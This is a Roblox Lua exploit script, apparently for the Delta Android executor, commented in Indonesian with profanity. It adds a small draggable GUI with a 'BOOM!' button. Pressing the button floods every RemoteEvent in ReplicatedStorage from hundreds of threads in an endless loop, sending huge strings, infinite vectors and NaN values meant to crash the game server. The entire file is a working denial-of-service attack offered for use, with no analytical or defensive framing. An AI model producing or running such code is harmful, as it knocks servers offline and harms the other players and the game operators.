-- [[ QUANTUM V13.0 - MINI HYBRID DESTROYER ]]
-- Gabungan GUI Mini + Script Crasher Paling Bngsat buat Delta Android

local QuantumMini = Instance.new("ScreenGui")
local MiniFrame = Instance.new("Frame")
local CrashBtn = Instance.new("TextButton")
local MiniTitle = Instance.new("TextLabel")

-- Setup UI (Compact & Stealth)
QuantumMini.Name = "QuantumV13_Mini_Hybrid"
QuantumMini.Parent = game:GetService("CoreGui")

MiniFrame.Name = "MiniFrame"
MiniFrame.Parent = QuantumMini
MiniFrame.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
MiniFrame.Position = UDim2.new(0.05, 0, 0.4, 0)
MiniFrame.Size = UDim2.new(0, 140, 0, 70) -- Kecil banget, bngsat!
MiniFrame.Active = true
MiniFrame.Draggable = true

MiniTitle.Parent = MiniFrame
MiniTitle.Size = UDim2.new(1, 0, 0, 18)
MiniTitle.Text = "Q-V13 MINI"
MiniTitle.TextColor3 = Color3.fromRGB(255, 0, 0)
MiniTitle.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
MiniTitle.TextSize = 11
MiniTitle.Font = Enum.Font.GothamBold

CrashBtn.Parent = MiniFrame
CrashBtn.Position = UDim2.new(0.1, 0, 0.35, 0)
CrashBtn.Size = UDim2.new(0.8, 0, 0, 35)
CrashBtn.BackgroundColor3 = Color3.fromRGB(150, 0, 0)
CrashBtn.Text = "BOOM!"
CrashBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
CrashBtn.TextSize = 14
CrashBtn.Font = Enum.Font.GothamBold

-- [[ CORE DESTROYER LOGIC ]]
CrashBtn.MouseButton1Click:Connect(function()
    CrashBtn.Text = "SENT!"
    CrashBtn.BackgroundColor3 = Color3.fromRGB(50, 0, 0)
    
    local RS = game:GetService("ReplicatedStorage")
    local Remotes = {}
    for _, v in pairs(RS:GetDescendants()) do
        if v:IsA("RemoteEvent") then table.insert(Remotes, v) end
    end

    -- Pengeboman Brutal Mulai di Sini!
    task.spawn(function()
        while task.wait() do
            for i = 1, 300 do -- 300 thread sekaligus buat ngeratain server!
                task.spawn(function()
                    for _, Remote in pairs(Remotes) do
                        Remote:FireServer(
                            string.rep("QUANTUM_MINI_CRASH_", 1000), 
                            Vector3.new(math.huge, math.huge, math.huge),
                            {["Error"] = 0/0, ["Crash"] = true}
                        )
                    end
                end)
            end
        end
    end)
end)

print("━━━━━━━━━━━━━━━━━━━━━━━━━━━")
print("QUANTUM MINI HYBRID READY! SIKAT SERVERNYA, BNGSAT!")
print("━━━━━━━━━━━━━━━━━━━━━━━━━━━")

